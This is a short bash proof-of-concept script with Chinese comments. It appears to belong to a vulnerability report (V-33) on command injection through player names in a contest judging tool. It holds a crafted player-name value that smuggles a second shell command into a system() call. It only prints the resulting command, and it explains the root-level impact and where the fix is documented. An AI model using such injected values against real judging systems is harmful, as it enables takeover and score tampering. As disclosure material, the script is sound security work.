#!/usr/bin/env bash
# 仅做漏洞研究，请勿用于真实比赛！！！
# V-33 验证性 PoC：演示玩家名被拼接进 system() 命令模板的结果。
# 不执行任何命令、不接触真实评测环境——只打印拼接结果与触发条件。
set -u

name='pwned;touch /tmp/arbiter_owned  #'
home='/opt/arbiter'

# evalPlayer 实际模板（0x99a47）：cp -rf <home>/players/day<N>/<player>/* ./
cmd="cp -rf ${home}/players/day1/${name}/* ./"

echo "[1] 名单文件中玩家名字段："
printf '    %s\n\n' "$name"
echo "[2] 评测器将交给 system() 的命令："
printf '    %s\n\n' "$cmd"
echo "[3] shell 解析后实际执行："
# 只做 dry-run 解析，不执行；用 bash -n 检查语法并展示分号切分
printf '    %s\n' "$cmd" | sed 's/;/\n    /g'
echo
echo "[触发条件] GUI 导入该名单 → 选中该玩家 → 开始评测；评测器以 root 启动时命令以 root 执行。"
echo "[危害]     评测器权限命令执行（可留 SUID shell / 篡改成绩）。"
echo "[修复]     见 docs/vulnerabilities/V-33-playername-command-injection.md 第 6 节。"
